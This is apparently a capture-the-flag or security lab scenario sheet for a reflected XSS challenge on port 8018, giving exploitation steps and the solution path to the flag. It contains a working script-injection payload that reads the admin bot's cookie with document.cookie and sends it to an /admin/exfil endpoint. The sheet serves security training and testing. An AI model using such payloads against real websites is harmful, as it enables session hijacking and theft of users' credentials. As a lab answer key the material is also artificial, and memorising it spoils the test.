# Scenario 018 — Reflected XSS via GET parameter

**Port:** 8018 · **Difficulty:** easy · **Mode:** black-box

## Exploit
1. Confirm reflection: `GET /?q=<b>x</b>` → `x` rendered bold.
2. Build a payload that fires `/admin/exfil` with the bot's cookie:
   ```
   /?q="><script>fetch('/admin/exfil?token='+document.cookie.split('=')[1])</script>
   ```
3. Submit the full URL to `/report` so the admin bot visits it.
4. Wait ~1 s, then `GET /flag-status` to retrieve the flag.

The `/flag-status` route is the verifier endpoint (`flag_strategy: http`).
